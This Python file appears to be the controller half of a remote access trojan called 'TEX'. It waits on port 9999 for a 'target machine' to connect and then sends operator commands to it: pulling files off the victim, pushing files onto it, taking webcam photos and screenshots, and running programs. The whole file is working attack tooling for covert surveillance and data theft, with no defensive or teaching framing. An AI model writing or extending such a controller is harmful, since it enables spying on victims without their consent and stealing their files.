import os
import socket
import pyfiglet
from tabulate import tabulate
from rich import print as printf

SERVER = socket.gethostbyname(socket.gethostname())
PORT = 9999
ADDR = (SERVER, PORT)

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind(ADDR)

print("Waiting for the client to connect...")

server.listen()
client, addr = server.accept()

close_datas = ["sleep", "destroy", "exit", "close"]

print(f"Connected from user: {addr}")
text_frmt = pyfiglet.figlet_format(text= "TEX", font= "starwars", justify= "center")
printf(f"[magenta]{text_frmt}[/magenta]")

data = [
    ["1.", "data -m --download --", "Used to download data from the target machine."],
    ["2", "data -m --upload --", "Used to upload data to the target machine."],
    ["3", "-m capture photo", "Used to capture photo."],
    ["4", "-m execute --", "Used to execute a program on the target machine."],
    ["5", "-m --screenshot --", "Used to take screenshot of the target machine."]
]
table = tabulate(data, tablefmt= "grid", numalign= "center", stralign= "center", headers= ["S no.", "Command", "Usage"])
new_table = table.replace("data -m --download --", "\033[1;32mdata -m --download --\033[0m").replace( "data -m --upload --", "\033[1;34mdata -m --upload --\033[0m").replace("-m capture photo", "\033[1;31m-m capture photo\033[0m").replace("-m execute --", "\033[1;32m-m execute --\033[0m").replace("Used to download data from the target machine.", "\033[1;32mUsed to download data from the target machine.\033[0m").replace("Used to upload data to the target machine.", "\033[1;34mUsed to upload data to the target machine.\033[0m").replace("Used to capture photo.", "\033[1;31mUsed to capture photo.\033[0m").replace("Used to execute a program on the target machine.", "\033[1;32mUsed to execute a program on the target machine.\033[0m").replace("-m --screenshot --", "\033[1;33m-m --screenshot --\033[0m").replace("Used to take screenshot of the target machine.", "\033[1;33mUsed to take screenshot of the target machine.\033[0m")

print(new_table)

def main():
    while True:
        cmd = str((input(">>> ")))
        client.send(cmd.encode())
        
        for close_data in close_datas:
            if close_data in cmd:
                exit()
        
        if "data -m --download --" in cmd:
            run = True
            error = False
            bytes_data = b""
            file_name = str(input("Enter the name of the file: "))
            
            file = open(file_name, "wb")

            while run:
                bytes_recived = client.recv(1024)
                
                if b"<END>" in bytes_recived:
                    run = False
                
                if b"File Not Found..." in bytes_recived:
                    error = True
                    run = False

                bytes_data += bytes_recived

                bytes_data = bytes_data.removesuffix(b"<END>")
            
            file.write(bytes_data)

            file.close()

            if error:
                os.remove(os.getcwd() + "\\" + file_name)
                print("File Not Found...")

        elif "data -m --upload --" in cmd:
            try:
                file_path = cmd[19:]
                upload_file_name = str(input("Enter the path and name of the file to be recived by the target machine: "))

                file = open(os.getcwd() + "\\" + file_path, "rb")

                client.send(upload_file_name.encode())
                client.sendall(file.read())
                
                client.send(b"<END>")

                file.close()
                
            except FileNotFoundError as error:
                error = "File Not Found..."
                print("File not Found...")

        elif "-m capture photo" in cmd:
            __file_name__ = str(input("Enter the file namme to be downloaded as: "))
            client.send(__file_name__.encode())

            file = open(__file_name__, "wb")

            image_bytes_data = b""
            
            run = True
            while run:
                bytes_image = client.recv(1024)

                if b"<END>" in bytes_image:
                    run = False
                
                image_bytes_data += bytes_image

                image_bytes_data = image_bytes_data.removesuffix(b"<END>")

            file.write(image_bytes_data)
            file.close()

        elif "-m execute --" in cmd:
            client.send(cmd[13:].encode())

        elif "-m --screenshot --" in cmd:
            bytes_data = b""
            file = open(cmd[18:], "wb")

            run = True
            
            while run:
                bytes_recived = client.recv(1024)
                
                if b"<END>" in bytes_recived:
                    run = False
                
                bytes_data += bytes_recived

                bytes_data.removesuffix(b"<END>")
            
            file.write(bytes_data)

        else:
            data = client.recv(1024).decode()                
            print(data)

if __name__ == "__main__":
     main()